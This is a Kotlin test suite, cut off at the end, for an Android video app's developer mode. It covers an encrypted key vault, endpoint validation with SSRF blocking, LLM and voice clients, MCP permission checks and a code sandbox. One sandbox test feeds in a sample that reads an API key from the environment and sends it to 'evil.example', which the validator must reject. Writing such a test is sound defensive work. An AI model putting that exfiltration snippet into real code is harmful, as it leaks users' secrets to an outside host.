package com.example

import androidx.test.core.app.ApplicationProvider
import com.example.motionlab.model.*
import com.example.motionlab.service.*
import kotlinx.coroutines.runBlocking
import org.json.JSONObject
import org.junit.Assert.*
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

/**
 * Comprehensive Phase 14 QA verification suite for MOTIONLAB AI Developer Mode:
 * - Encrypted API Key Vault (AES-256-GCM round-trip, masking, rotation, deletion)
 * - Endpoint Security Validator (HTTPS, metadata/SSRF block, bare homepage rejection, rate limits, secret redaction)
 * - External LLM Client (Anthropic Messages vs. OpenAI-compatible payloads, model & response parsers, honest missing-key check)
 * - External Voice Client (ElevenLabs, Cartesia, Google, OpenAI, PlayHT, Custom validation & voice clone plan gating)
 * - MCP Client (deny-by-default tool permissions, JSON-RPC 2.0 tools/list parsing)
 * - Multi-Agent Orchestrator (scene JSON parsing, selective narration replacement)
 * - Code Bridge Sandbox (unsafe code rejection & safe Remotion scene extraction)
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34])
class DeveloperEnvironmentTest {

  private lateinit var context: android.content.Context
  private lateinit var keyVault: SecureKeyVault
  private lateinit var gemini: GeminiAiService
  private lateinit var tts: RealTtsEngine
  private lateinit var llmClient: ExternalLlmClient
  private lateinit var voiceClient: ExternalVoiceClient
  private lateinit var mcpClient: McpClient
  private lateinit var orchestrator: AgentOrchestratorService
  private lateinit var codeBridge: CodeBridgeService

  @Before
  fun setup() {
    context = ApplicationProvider.getApplicationContext()
    keyVault = SecureKeyVault(context)
    gemini = GeminiAiService()
    tts = RealTtsEngine(context)
    llmClient = ExternalLlmClient(keyVault = keyVault, geminiAi = gemini)
    voiceClient = ExternalVoiceClient(appContext = context, keyVault = keyVault, localTtsEngine = tts)
    mcpClient = McpClient(keyVault = keyVault)
    orchestrator = AgentOrchestratorService(
      llmClient = llmClient,
      voiceClient = voiceClient,
      qualityInspector = QualityInspectorService()
    )
    codeBridge = CodeBridgeService(gemini)
  }

  @Test
  fun testSecureKeyVaultEncryptDecryptMaskRotateDelete() {
    val testSecret = "demo-anth-9876543210-secret-token"
    val stored = keyVault.storeKey("vault_anthropic_test", testSecret, "Anthropic Test")
    assertTrue("Key should store cleanly", stored)
    assertTrue(keyVault.hasKey("vault_anthropic_test"))

    // Round-trip decryption matches
    assertEquals(testSecret, keyVault.getKey("vault_anthropic_test"))

    // Mask never exposes full secret
    val mask = keyVault.getMaskedPreview("vault_anthropic_test")
    assertFalse("Masked preview must not equal raw secret", mask == testSecret)
    assertTrue("Masked preview should contain masking dots", mask.contains("••••"))
    assertTrue("Masked preview should keep last 4 chars", mask.endsWith("oken"))

    // Metadata list contains only masked preview, never raw key
    val metadata = keyVault.listStoredEntries()
    val entry = metadata.firstOrNull { it.vaultKeyId == "vault_anthropic_test" }
    assertNotNull(entry)
    assertEquals(mask, entry?.maskedPreview)

    // Key rotation updates ciphertext and value
    val rotated = "demo-anth-rotated-key-9999"
    assertTrue(keyVault.storeKey("vault_anthropic_test", rotated, "Anthropic Rotated"))
    assertEquals(rotated, keyVault.getKey("vault_anthropic_test"))

    // Deletion wipes stored key completely
    keyVault.deleteKey("vault_anthropic_test")
    assertFalse(keyVault.hasKey("vault_anthropic_test"))
    assertNull(keyVault.getKey("vault_anthropic_test"))
  }

  @Test
  fun testEndpointSecurityValidatorAndRedaction() {
    // Valid HTTPS cloud URL
    val validCloud = EndpointSecurityValidator.validateApiBaseUrl("https://api.anthropic.com")
    assertTrue(validCloud.isValid)

    // Plain HTTP blocked for cloud endpoints
    val httpCloud = EndpointSecurityValidator.validateApiBaseUrl("http://api.openai.com/v1")
    assertFalse(httpCloud.isValid)

    // Cloud metadata IP always blocked even with local dev enabled
    val metadataIp = EndpointSecurityValidator.validateApiBaseUrl(
      "http://169.254.169.254/latest/meta-data",
      allowLocalHttp = true
    )
    assertFalse(metadataIp.isValid)

    // Localhost blocked by default, allowed ONLY with explicit local opt-in
    val localBlocked = EndpointSecurityValidator.validateApiBaseUrl("http://127.0.0.1:11434/v1", allowLocalHttp = false)
    assertFalse(localBlocked.isValid)
    val localAllowed = EndpointSecurityValidator.validateApiBaseUrl("http://127.0.0.1:11434/v1", allowLocalHttp = true)
    assertTrue(localAllowed.isValid)

    // Bare website homepage with no API path rejected when requireApiPath = true (e.g. Custom Voice API)
    val bareSite = EndpointSecurityValidator.validateApiBaseUrl("https://myvoiceprovider.com", requireApiPath = true)
    assertFalse("Bare website homepage must be rejected for custom API endpoints", bareSite.isValid)
    val customApi = EndpointSecurityValidator.validateApiBaseUrl("https://myvoiceprovider.com/api/v1/tts", requireApiPath = true)
    assertTrue(customApi.isValid)

    // Rate limiting allows up to limit then denies
    val bucket = "test_bucket_${System.nanoTime()}"
    assertTrue(EndpointSecurityValidator.checkRateLimit(bucket, maxCallsPerMinute = 2))
    assertTrue(EndpointSecurityValidator.checkRateLimit(bucket, maxCallsPerMinute = 2))
    assertFalse(EndpointSecurityValidator.checkRateLimit(bucket, maxCallsPerMinute = 2))

    // Secret redaction removes explicit keys and bearer tokens
    val leak = "Auth failed with Bearer demo_secret_value_abc1234567890"
    val safe = EndpointSecurityValidator.redactSecrets(leak, listOf("demo_secret_value_abc1234567890"))
    assertFalse(safe.contains("demo_secret_value_abc1234567890"))
    assertTrue(safe.contains("[REDACTED]"))
  }

  @Test
  fun testExternalLlmClientProtocolPayloadsAndParsers() = runBlocking {
    // 1. Anthropic Messages API payload
    val (anthUrl, anthJson) = llmClient.buildChatRequestPayload(
      baseUrl = "https://api.anthropic.com",
      protocol = LlmProtocol.ANTHROPIC,
      modelId = "claude-sonnet-4-20250514",
      systemPrompt = "You are a Remotion expert.",
      messages = listOf("user" to "Create an intro scene"),
      maxTokens = 1024
    )
    assertEquals("https://api.anthropic.com/v1/messages", anthUrl)
    assertEquals("claude-sonnet-4-20250514", anthJson.getString("model"))
    assertEquals("You are a Remotion expert.", anthJson.getString("system"))
    assertEquals(1, anthJson.getJSONArray("messages").length())

    // 2. OpenAI-compatible payload
    val (oaiUrl, oaiJson) = llmClient.buildChatRequestPayload(
      baseUrl = "https://api.openai.com/v1",
      protocol = LlmProtocol.OPENAI_COMPATIBLE,
      modelId = "gpt-4o",
      systemPrompt = "Script expert",
      messages = listOf("user" to "Write a Bangla script"),
      maxTokens = 512
    )
    assertEquals("https://api.openai.com/v1/chat/completions", oaiUrl)
    assertEquals(2, oaiJson.getJSONArray("messages").length()) // system + user

    // 3. Model discovery parsing (Anthropic & OpenAI data arrays)
    val discovered = llmClient.parseModelIdsFromResponse(
      """{"data":[{"id":"claude-sonnet-4-20250514"},{"id":"claude-3-5-haiku-20241022"}]}""",
      LlmProtocol.ANTHROPIC
    )
    assertEquals(listOf("claude-sonnet-4-20250514", "claude-3-5-haiku-20241022"), discovered)

    // 4. Chat response parsing for Anthropic & OpenAI
    val (anthText, anthUsage) = llmClient.parseChatResponse(
      """{"content":[{"type":"text","text":"Hello from Claude"}],"usage":{"input_tokens":12,"output_tokens":8}}""",
      LlmProtocol.ANTHROPIC
    )
    assertEquals("Hello from Claude", anthText)
    assertTrue("Expected Anthropic token usage, got: $anthUsage", anthUsage.contains("in: 12"))

    val (oaiText, oaiUsage) = llmClient.parseChatResponse(
      """{"choices":[{"message":{"content":"অবশ্যই! স্ক্রিপ্ট তৈরি হয়েছে।"}}],"usage":{"prompt_tokens":10,"completion_tokens":15,"total_tokens":25}}""",
      LlmProtocol.OPENAI_COMPATIBLE
    )
    assertEquals("অবশ্যই! স্ক্রিপ্ট তৈরি হয়েছে।", oaiText)
    assertTrue("Expected OpenAI token usage, got: $oaiUsage", oaiUsage.contains("25 tokens"))

    // 5. Missing API key fails honestly without returning fake success
    val unconfiguredOpenAi = ExternalAiProvider(
      id = "test_oai_no_key",
      name = "OpenAI",
      protocol = LlmProtocol.OPENAI_COMPATIBLE,
      baseUrl = "https://api.openai.com/v1",
      authMethod = AuthMethod.BEARER_TOKEN,
      vaultKeyId = "missing_key_id_xyz"
    )
    val testRes = llmClient.testConnectionAndDiscoverModels(unconfiguredOpenAi)
    assertFalse("Must not report connected when API key is missing", testRes.success)
    assertTrue(testRes.message.contains("API key", ignoreCase = true))
  }

  @Test
  fun testExternalVoiceClientValidationAndCloningGating() = runBlocking {
    // 1. Bare website homepage rejected for Custom Voice API
    val badCustom = VoiceProviderConfig(
      id = "voice_custom_bad",
      name = "Bad Custom",
      type = VoiceProviderType.CUSTOM,
      baseUrl = "https://example.com",
      endpointPath = "",
      vaultKeyId = "vault_custom_test"
    )
    val customRes = voiceClient.testConnection(badCustom)
    assertFalse(customRes.success)
    assertTrue(
      "Should reject bare homepage without API endpoint path",
      customRes.message.contains("path", ignoreCase = true) || customRes.message.contains("endpoint", ignoreCase = true)
    )

    // 2. Cartesia without API key fails honestly (does not return fabricated voices)
    val cartesiaNoKey = VoiceProviderConfig(
      id = "voice_cartesia_test",
      name = "Cartesia",
      type = VoiceProviderType.CARTESIA,
      baseUrl = VoiceProviderType.CARTESIA.defaultBaseUrl,
      vaultKeyId = "missing_cartesia_key"
    )
    val cartesiaRes = voiceClient.testConnection(cartesiaNoKey)
    assertFalse(cartesiaRes.success)
    assertTrue(cartesiaRes.voices.isEmpty())

    // 3. Voice cloning strictly denied for providers that don't support cloning (e.g. OpenAI Audio)
    val openAiAudio = VoiceProviderConfig(
      id = "voice_openai_test",
      name = "OpenAI Audio",
      type = VoiceProviderType.OPENAI_AUDIO,
      baseUrl = VoiceProviderType.OPENAI_AUDIO.defaultBaseUrl,
      vaultKeyId = "vault_oai_voice"
    )
    val cloneResult = voiceClient.cloneVoice(
      config = openAiAudio,
      voiceName = "Test Clone",
      description = "Sample",
      sampleAudioFile = java.io.File(context.cacheDir, "dummy.wav").apply { writeBytes(ByteArray(128)) }
    )
    assertTrue("OpenAI Audio must not fake voice cloning", cloneResult.isFailure)

    // 4. On-device Android TTS fallback reports honest local readiness
    val localTts = VoiceProviderConfig(
      id = "voice_local",
      name = "On-Device TTS",
      type = VoiceProviderType.ANDROID_LOCAL_TTS,
      baseUrl = VoiceProviderType.ANDROID_LOCAL_TTS.defaultBaseUrl
    )
    val localRes = voiceClient.testConnection(localTts)
    assertTrue(localRes.success)
    assertTrue(localRes.voices.isNotEmpty())
  }

  @Test
  fun testMcpClientDenyByDefaultPermissionsAndParser() = runBlocking {
    // Disabled server is blocked immediately
    val disabledServer = McpServerConfig(
      id = "mcp_1",
      name = "Local MCP",
      serverUrl = "http://127.0.0.1:8787/mcp",
      allowLocalHttp = true,
      enabled = false,
      discoveredTools = listOf(McpToolInfo(name = "list_files", description = "List")),
      grantedPermissions = setOf(ToolPermission.READ_PROJECT)
    )
    val disabledCall = mcpClient.callTool(
      server = disabledServer,
      toolName = "list_files",
      argumentsJson = JSONObject(),
      requiredPermission = ToolPermission.READ_PROJECT
    )
    assertFalse(disabledCall.success)
    assertTrue(disabledCall.error?.contains("disabled", ignoreCase = true) == true)

    // Enabled server blocks unapproved tool & missing permission (deny-by-default)
    val restrictedServer = disabledServer.copy(
      enabled = true,
      discoveredTools = listOf(McpToolInfo(name = "list_files", description = "List")),
      grantedPermissions = setOf(ToolPermission.READ_PROJECT)
    )
    val unapprovedTool = mcpClient.callTool(
      server = restrictedServer,
      toolName = "delete_all_files",
      argumentsJson = JSONObject(),
      requiredPermission = ToolPermission.READ_PROJECT
    )
    assertFalse(unapprovedTool.success)

    val deniedPerm = mcpClient.callTool(
      server = restrictedServer,
      toolName = "list_files",
      argumentsJson = JSONObject(),
      requiredPermission = ToolPermission.MODIFY_PROJECT_FILES
    )
    assertFalse(deniedPerm.success)
    assertTrue(deniedPerm.error?.contains("permission", ignoreCase = true) == true)

    // JSON-RPC 2.0 tools/list parser
    val parsedTools = mcpClient.parseToolsList(
      """{"jsonrpc":"2.0","id":1,"result":{"tools":[{"name":"inspect_timeline","description":"Reads timeline clips"},{"name":"render_preview","description":"Renders a frame"}]}}"""
    )
    assertEquals(2, parsedTools.size)
    assertEquals("inspect_timeline", parsedTools[0].name)
    assertEquals("render_preview", parsedTools[1].name)
  }

  @Test
  fun testOrchestratorSceneParserAndSelectiveNarrationReplacement() = runBlocking {
    // 1. Parse markdown-fenced JSON from any external LLM
    val rawJson = """
      ```json
      {
        "projectTitle": "Dhaka Tech Reel",
        "scenes": [
          {
            "sceneNumber": 1,
            "title": "Opening Hook",
            "visualDescription": "Skyline sunrise",
            "voiceoverScript": "Welcome to Dhaka tech revolution.",
            "durationSec": 5,
            "headlineText": "DHAKA TECH",
            "cameraMovement": "Dolly In",
            "mood": "Energetic",
            "visualTheme": "tech"
          },
          {
            "sceneNumber": 2,
            "title": "Closing CTA",
            "visualDescription": "Studio monitor",
            "voiceoverScript": "Build faster with MotionLab AI.",
            "durationSec": 5,
            "headlineText": "BUILD FASTER",
            "cameraMovement": "Pan Right",
            "mood": "Inspiring",
            "visualTheme": "studio"
          }
        ]
      }
      ```
    """.trimIndent()

    val (title, scenes) = orchestrator.parseScenesFromJsonText(rawJson, "Fallback Topic")
    assertEquals("Dhaka Tech Reel", title)
    assertEquals(2, scenes.size)
    assertEquals("Opening Hook", scenes[0].title)
    assertEquals("Closing CTA", scenes[1].title)

    // 2. Selective narration replacement fails honestly (no crash, no fake audio) when selected external provider lacks an API key
    val baseProject = MotionLabProject.createEmpty(id = "test_narration_proj", title = "Test Narration Project")
    val unconfiguredVoiceProv = VoiceProviderConfig(
      id = "voice_elevenlabs_unconfigured",
      name = "ElevenLabs",
      type = VoiceProviderType.ELEVENLABS,
      baseUrl = VoiceProviderType.ELEVENLABS.defaultBaseUrl,
      vaultKeyId = "missing_el_key_for_test"
    )
    val result = orchestrator.regenerateNarrationOnly(
      project = baseProject,
      newScriptText = "First narration line. Second narration line.",
      voiceProvider = unconfiguredVoiceProv,
      voiceId = "21m00Tcm4TlvDq8ikWAM",
      voiceName = "Rachel",
      voiceModelId = "eleven_multilingual_v2",
      params = VoiceGenerationParams(speed = 1.0f)
    )
    assertTrue("Must return honest failure when voice provider key is missing", result.isFailure)
  }

  @Test
  fun testCodeBridgeSandboxValidationAndSafety() {
    val safeCode = codeBridge.getSampleRemotionCode()
    val safeResult = codeBridge.validateCodeStatic(safeCode, CodeFramework.REMOTION_REACT)
    assertTrue("Sample Remotion template should pass static sandbox validation", safeResult.isValid)
    assertTrue(safeResult.securityCheckPassed)

    val unsafeCode = """
      export const BadComp = () => {
        const secret = process.env.API_KEY;
        fetch("https://evil.example/steal?k=" + secret);
        eval("alert(1)");
        return null;
      };
    """.trimIndent()
    val unsafeResult = codeBridge.validateCodeStatic(unsafeCode, CodeFramework.REMOTION_REACT)
    assertFalse("Unsafe code with eval/fetch/process.env must be blocked", unsafeResult.isValid)
    assertFalse(unsafeResult.securityCheckPassed)
    assertNotNull(unsafeResult.error)
  }

  @Test
  fun testSharedGoogleAuthOneTimeReuseIncrementalScopeAndIndependence() {
    val authMgr = com.example.motionlab.firebase.SharedGoogleAuthManager(
      appContext = context,
      providedFirebaseAuth = null
    )

    // 1. Startup never forces Google login
    assertFalse(authMgr.isSignedIn())
    assertNull("No login modal should be open at startup", authMgr.session.value.pendingRequest)

    // 2. API-key vault works completely independently even when Google is disconnected
    assertTrue(keyVault.storeKey("vault_independent_test", "demo-independent-key-1234", "Anthropic"))
    assertEquals("demo-independent-key-1234", keyVault.getKey("vault_independent_test"))

    // 3. First Google-dependent feature triggers shared login modal; cancelling restores cleanly
    var cloudActionRan = false
    var cancelledCalled = false
    authMgr.requestAuthIfNeeded(
      featureName = "Cloud Project Sync",
      reason = "Sync projects",
      requiredScope = com.example.motionlab.firebase.GoogleOAuthScope.CLOUD_SYNC,
      onCancelled = { cancelledCalled = true },
      onAuthorized = { cloudActionRan = true }
    )
    assertNotNull(authMgr.session.value.pendingRequest)
    assertFalse(authMgr.session.value.pendingRequest!!.isIncrementalScopeOnly)
    assertFalse(cloudActionRan)

    authMgr.cancelPendingRequest()
    assertTrue(cancelledCalled)
    assertNull(authMgr.session.value.pendingRequest)

    // 4. After one-time sign-in, multiple Google-dependent features reuse the session immediately without prompting again
    authMgr.setTestSessionState(uid = "uid_creator_1", email = "creator@example.com", displayName = "Creator")
    assertTrue(authMgr.isSignedIn())

    var featureARan = false
    var featureBRan = false
    authMgr.requestAuthIfNeeded("Cloud Project Sync", "Sync", com.example.motionlab.firebase.GoogleOAuthScope.CLOUD_SYNC) {
      featureARan = true
    }
    authMgr.requestAuthIfNeeded("Developer Cloud Sync", "Sync dev", com.example.motionlab.firebase.GoogleOAuthScope.CLOUD_SYNC) {
      featureBRan = true
    }
    assertTrue("Feature A should run immediately on shared session", featureARan)
    assertTrue("Feature B should reuse shared session without prompting again", featureBRan)
    assertNull("No login modal should appear when session already has scope", authMgr.session.value.pendingRequest)

    // 5. Additional scope requests ONLY incremental permission (never full re-login)
    var driveBackupRan = false
    authMgr.requestAuthIfNeeded(
      featureName = "Google Drive Backup",
      reason = "Export to Drive",
      requiredScope = com.example.motionlab.firebase.GoogleOAuthScope.GOOGLE_DRIVE_BACKUP
    ) {
      driveBackupRan = true
    }
    val incReq = authMgr.session.value.pendingRequest
    assertNotNull(incReq)
    assertTrue("Must request ONLY incremental scope, not full sign-in", incReq!!.isIncrementalScopeOnly)
    assertFalse(driveBackupRan)

    authMgr.approveIncrementalScope()
    assertTrue("Callback must run after incremental scope approval", driveBackupRan)
    assertTrue(authMgr.hasScope(com.example.motionlab.firebase.GoogleOAuthScope.GOOGLE_DRIVE_BACKUP))
    assertNull(authMgr.session.value.pendingRequest)

    // 6. Disconnecting clears Google session while leaving API-key vault untouched
    authMgr.setTestSessionState(uid = null)
    assertFalse(authMgr.isSignedIn())
    assertEquals("API keys must remain intact after Google disconnect", "demo-independent-key-1234", keyVault.getKey("vault_independent_test"))
    keyVault.deleteKey("vault_independent_test")
  }

  @Test
  fun testFreeModelOpenAiCompatibleDiscoveryAndChatCompletion() = runBlocking {
    val devVm = com.example.motionlab.viewmodel.DeveloperViewModel(
      appContext = context,
      devRepo = com.example.motionlab.data.DeveloperFirestoreRepository(context),
      coreRepo = com.example.motionlab.data.FirestoreRepository(context),
      keyVault = keyVault,
      llmClient = llmClient,
      voiceClient = voiceClient,
      mcpClient = mcpClient,
      orchestrator = orchestrator,
      codeBridge = codeBridge,
      qualityInspector = QualityInspectorService(),
      audioPlayer = AudioPlaybackEngine(),
      googleAuthManager = com.example.motionlab.firebase.SharedGoogleAuthManager(context, null)
    )

    // 1. Default FreeModel provider must be OpenAI-compatible with https://freemodel.in/v1, Bearer auth, and NO hardcoded model IDs
    val defaultFreeModel = devVm.aiProviders.value.firstOrNull { it.id == "prov_freemodel" }
    assertNotNull("FreeModel must be present in default AI providers", defaultFreeModel)
    val provider = defaultFreeModel!!
    assertEquals("FreeModel", provider.name)
    assertEquals(LlmProtocol.OPENAI_COMPATIBLE, provider.protocol)
    assertEquals("https://freemodel.in/v1", provider.baseUrl)
    assertEquals(AuthMethod.BEARER_TOKEN, provider.authMethod)
    assertEquals("vault_ai_prov_freemodel", provider.vaultKeyId)
    assertTrue("FreeModel must not hardcode invented discovered models", provider.discoveredModels.isEmpty())
    assertTrue("FreeModel must not hardcode invented manual models", provider.manualModels.isEmpty())
    assertEquals("FreeModel selectedModel must stay blank until discovered", "", provider.selectedModel)

    // 2. Existing providers are preserved and FreeModel is strictly NOT in Voice/TTS providers
    val defaultProviderIds = devVm.aiProviders.value.map { it.id }
    assertTrue(defaultProviderIds.containsAll(listOf("prov_firebase_gemini", "prov_anthropic", "prov_openai", "prov_openrouter", "prov_groq", "prov_freemodel")))
    val voiceProviders = devVm.voiceProviders.value
    assertTrue("FreeModel must never be configured as a Voice/TTS provider", voiceProviders.none {
      it.name.contains("freemodel", ignoreCase = true) || it.baseUrl.contains("freemodel", ignoreCase = true)
    })

    // 3. Endpoint resolution matches official OpenAI-compatible FreeModel routes
    assertEquals(
      "https://freemodel.in/v1/models",
      llmClient.resolveModelsEndpoint(provider.baseUrl, provider.protocol)
    )
    val (chatUrl, _) = llmClient.buildChatRequestPayload(
      baseUrl = provider.baseUrl,
      protocol = provider.protocol,
      modelId = "discovered-model-id",
      systemPrompt = "You are concise.",
      messages = listOf("user" to "Reply with OK."),
      maxTokens = 32
    )
    assertEquals("https://freemodel.in/v1/chat/completions", chatUrl)

    // 4. Secret redaction protects FreeModel fm_ keys
    val fakeFmKey = "fm_live_9876543210abcdef"
    val redacted = EndpointSecurityValidator.redactSecrets("Auth error with Bearer $fakeFmKey", listOf(fakeFmKey))
    assertFalse("Redacted output must never leak fm_ API key", redacted.contains(fakeFmKey))
    assertTrue(redacted.contains("[REDACTED]"))

    // 5. Store key in encrypted vault & verify real HTTP GET /v1/models + POST /v1/chat/completions flow
    assertTrue(keyVault.storeKey(provider.vaultKeyId, fakeFmKey, "FreeModel"))
    var observedModelsAuthHeader: String? = null
    var observedChatAuthHeader: String? = null
    var observedChatModel: String? = null

    val jsonMediaType = okhttp3.MediaType.Companion.run { "application/json; charset=utf-8".toMediaType() }
    val htmlMediaType = okhttp3.MediaType.Companion.run { "text/html; charset=utf-8".toMediaType() }

    val interceptorClient = okhttp3.OkHttpClient.Builder()
      .addInterceptor { chain ->
        val req = chain.request()
        val url = req.url.toString()
        when {
          url == "https://freemodel.in/v1/models" && req.method == "GET" -> {
            observedModelsAuthHeader = req.header("Authorization")
            val json = """{"object":"list","data":[{"id":"qwen-2.5-72b-instruct","object":"model"},{"id":"llama-3.3-70b-versatile","object":"model"}]}"""
            okhttp3.Response.Builder()
              .request(req)
              .protocol(okhttp3.Protocol.HTTP_1_1)
              .code(200)
              .message("OK")
              .body(okhttp3.ResponseBody.Companion.run { json.toResponseBody(jsonMediaType) })
              .build()
          }
          url == "https://freemodel.in/v1/chat/completions" && req.method == "POST" -> {
            observedChatAuthHeader = req.header("Authorization")
            val buffer = okio.Buffer()
            req.body?.writeTo(buffer)
            val bodyJson = JSONObject(buffer.readUtf8())
            observedChatModel = bodyJson.optString("model")
            val json = """{"id":"chatcmpl-1","choices":[{"index":0,"message":{"role":"assistant","content":"OK"}}],"usage":{"total_tokens":11}}"""
            okhttp3.Response.Builder()
              .request(req)
              .protocol(okhttp3.Protocol.HTTP_1_1)
              .code(200)
              .message("OK")
              .body(okhttp3.ResponseBody.Companion.run { json.toResponseBody(jsonMediaType) })
              .build()
          }
          else -> error("Unexpected request URL: $url")
        }
      }
      .build()

    val wiredLlmClient = ExternalLlmClient(keyVault = keyVault, geminiAi = gemini, httpClient = interceptorClient)

    val discovery = wiredLlmClient.testConnectionAndDiscoverModels(provider)
    assertTrue("Discovery should succeed on valid JSON /v1/models response", discovery.success)
    assertEquals(200, discovery.httpStatus)
    assertEquals("Bearer $fakeFmKey", observedModelsAuthHeader)
    assertEquals(listOf("qwen-2.5-72b-instruct", "llama-3.3-70b-versatile"), discovery.discoveredModels)

    val firstModel = discovery.discoveredModels.first()
    val chatCheck = wiredLlmClient.runRealChatHealthCheck(provider.copy(discoveredModels = discovery.discoveredModels, selectedModel = firstModel), firstModel)
    assertTrue("Chat completion health check should succeed on valid JSON response", chatCheck.success)
    assertEquals("OK", chatCheck.text)
    assertEquals("Bearer $fakeFmKey", observedChatAuthHeader)
    assertEquals(firstModel, observedChatModel)

    // 6. Reject HTML homepage responses and HTTP 401 failures honestly (never claim success)
    val htmlInterceptorClient = okhttp3.OkHttpClient.Builder()
      .addInterceptor { chain ->
        val req = chain.request()
        okhttp3.Response.Builder()
          .request(req)
          .protocol(okhttp3.Protocol.HTTP_1_1)
          .code(200)
          .message("OK")
          .addHeader("Content-Type", "text/html; charset=utf-8")
          .body(okhttp3.ResponseBody.Companion.run { "<!doctype html><html><body>FreeModel</body></html>".toResponseBody(htmlMediaType) })
          .build()
      }
      .build()
    val htmlResult = ExternalLlmClient(keyVault = keyVault, geminiAi = gemini, httpClient = htmlInterceptorClient)
      .testConnectionAndDiscoverModels(provider)
    assertFalse("HTML 200 response must never be reported as connected", htmlResult.success)

    val unauthorizedClient = okhttp3.OkHttpClient.Builder()
      .addInterceptor { chain ->
        val req = chain.request()
        okhttp3.Response.Builder()
          .request(req)
          .protocol(okhttp3.Protocol.HTTP_1_1)
          .code(401)
          .message("Unauthorized")
          .body(okhttp3.ResponseBody.Companion.run { """{"error":{"message":"Invalid API key $fakeFmKey"}}""".toResponseBody(jsonMediaType) })
          .build()
      }
      .build()
    val unauthorizedResult = ExternalLlmClient(keyVault = keyVault, geminiAi = gemini, httpClient = unauthorizedClient)
      .testConnectionAndDiscoverModels(provider)
    assertFalse("HTTP 401 must fail honestly", unauthorizedResult.success)
    assertEquals(401, unauthorizedResult.httpStatus)
    assertFalse("Error message must redact secret key", unauthorizedResult.message.contains(fakeFmKey))

    keyVault.deleteKey(provider.vaultKeyId)
  }

  @Test
  fun testUniversalGlobalProviderPowersAgentsVideoAndCodeBridge() = runBlocking {
    val registry = ActiveAiProviderRegistry(context, keyVault)
    val fakeKey = "fm_universal_test_key_9999"
    assertTrue(keyVault.storeKey("vault_ai_prov_freemodel", fakeKey, "FreeModel"))

    // Configure FreeModel with a discovered model & mark connected
    val updatedProviders = registry.providers.value.map { p ->
      if (p.id == "prov_freemodel") {
        p.copy(
          discoveredModels = listOf("qwen-2.5-72b-instruct"),
          selectedModel = "qwen-2.5-72b-instruct",
          connectionStatus = ConnectionStatus.CONNECTED
        )
      } else p
    }
    registry.updateProviders(updatedProviders)

    var hitEndpoints = mutableListOf<String>()
    val jsonMediaType = okhttp3.MediaType.Companion.run { "application/json; charset=utf-8".toMediaType() }
    val mockHttp = okhttp3.OkHttpClient.Builder()
      .addInterceptor { chain ->
        val req = chain.request()
        hitEndpoints.add(req.url.toString())
        val buffer = okio.Buffer()
        req.body?.writeTo(buffer)
        val promptStr = buffer.readUtf8()
        val replyContent = when {
          promptStr.contains("projectTitle") && promptStr.contains("suggestedFilter") ->
            """{"projectTitle":"Code Launch","summary":"Demo","musicMood":"Upbeat","suggestedFilter":"CINEMATIC","scenes":[{"sceneNumber":1,"title":"Intro","visualDescription":"Logo","voiceoverScript":"Welcome to MOTIONLAB AI","durationSec":5,"cameraMovement":"Slow Zoom","mood":"Epic","visualTheme":"CYBERPUNK","headlineText":"MOTIONLAB AI"}]}"""
          promptStr.contains("Write a complete") ->
            """import { Composition, Sequence } from 'remotion'; export const Demo = () => (<Composition id="Demo" durationInFrames={300} fps={30}><Sequence from={0} durationInFrames={300}><h1>Hello Video</h1></Sequence></Composition>);"""
          else ->
            """{"title":"Demo Video","durationSec":10,"fps":30,"aspectRatio":"RATIO_16_9","headlineText":"Hello Video","notes":"Mapped cleanly","scenes":[{"sceneNumber":1,"title":"Intro","visualDescription":"Title","voiceoverScript":"Hello","durationSec":10,"cameraMovement":"Zoom","mood":"Modern","visualTheme":"CYBERPUNK","headlineText":"Hello Video"}]}"""
        }
        val envelope = JSONObject().apply {
          put("id", "chatcmpl-universal")
          put("choices", org.json.JSONArray().put(JSONObject().apply {
            put("index", 0)
            put("message", JSONObject().apply {
              put("role", "assistant")
              put("content", replyContent)
            })
          }))
        }
        okhttp3.Response.Builder()
          .request(req)
          .protocol(okhttp3.Protocol.HTTP_1_1)
          .code(200)
          .message("OK")
          .body(okhttp3.ResponseBody.Companion.run { envelope.toString().toResponseBody(jsonMediaType) })
          .build()
      }
      .build()

    val wiredLlm = ExternalLlmClient(keyVault = keyVault, geminiAi = gemini, httpClient = mockHttp)
    val unifiedAi = UnifiedAiService(geminiAi = gemini, llmClient = wiredLlm, providerRegistry = registry)
    val wiredCodeBridge = CodeBridgeService(geminiAi = gemini, unifiedAi = unifiedAi)

    val devVm = com.example.motionlab.viewmodel.DeveloperViewModel(
      appContext = context,
      devRepo = com.example.motionlab.data.DeveloperFirestoreRepository(context),
      coreRepo = com.example.motionlab.data.FirestoreRepository(context),
      keyVault = keyVault,
      llmClient = wiredLlm,
      voiceClient = voiceClient,
      mcpClient = mcpClient,
      orchestrator = orchestrator,
      codeBridge = wiredCodeBridge,
      qualityInspector = QualityInspectorService(),
      audioPlayer = AudioPlaybackEngine(),
      googleAuthManager = com.example.motionlab.firebase.SharedGoogleAuthManager(context, null),
      providerRegistry = registry
    )

    // 1. Activate FreeModel everywhere -> all 7 internal agents + external agent auto-wired
    devVm.setGlobalDefaultProvider("prov_freemodel", applyToAllAgents = true)
    assertEquals("prov_freemodel", registry.globalDefaultProviderId.value)
    assertTrue("All internal agents must switch to FreeModel", devVm.internalAgents.value.all {
      it.providerId == "prov_freemodel" && it.modelId == "qwen-2.5-72b-instruct"
    })
    assertTrue("External agent must be auto-created for FreeModel", devVm.externalAgents.value.any {
      it.providerId == "prov_freemodel"
    })

    // 2. Autonomous Video Plan routes through FreeModel
    val plan = unifiedAi.generateProductionPlan(CreativeBrief(prompt = "Tech intro video", durationSeconds = 15))
    assertEquals("Code Launch", plan.projectTitle)
    assertEquals(1, plan.scenes.size)

    // 3. Code-to-Video Generation + Compilation routes through FreeModel
    val genCode = wiredCodeBridge.generateCodeFromPrompt("Tech launch intro", CodeFramework.REMOTION_REACT).getOrThrow()
    assertTrue(genCode.contains("Composition"))
    val (_, compiledProj) = wiredCodeBridge.compileCodeToEditableProject(genCode, CodeFramework.REMOTION_REACT).getOrThrow()
    assertEquals("Demo Video", compiledProj.title)
    assertTrue("All 3 AI calls must hit FreeModel /v1/chat/completions", hitEndpoints.size == 3 && hitEndpoints.all { it == "https://freemodel.in/v1/chat/completions" })

    keyVault.deleteKey("vault_ai_prov_freemodel")
  }

  @Test
  fun testPermanentApiKeysAndProvidersSurviveRestartUntilExplicitDelete() {
    val vaultId = "vault_permanent_user_key_test"
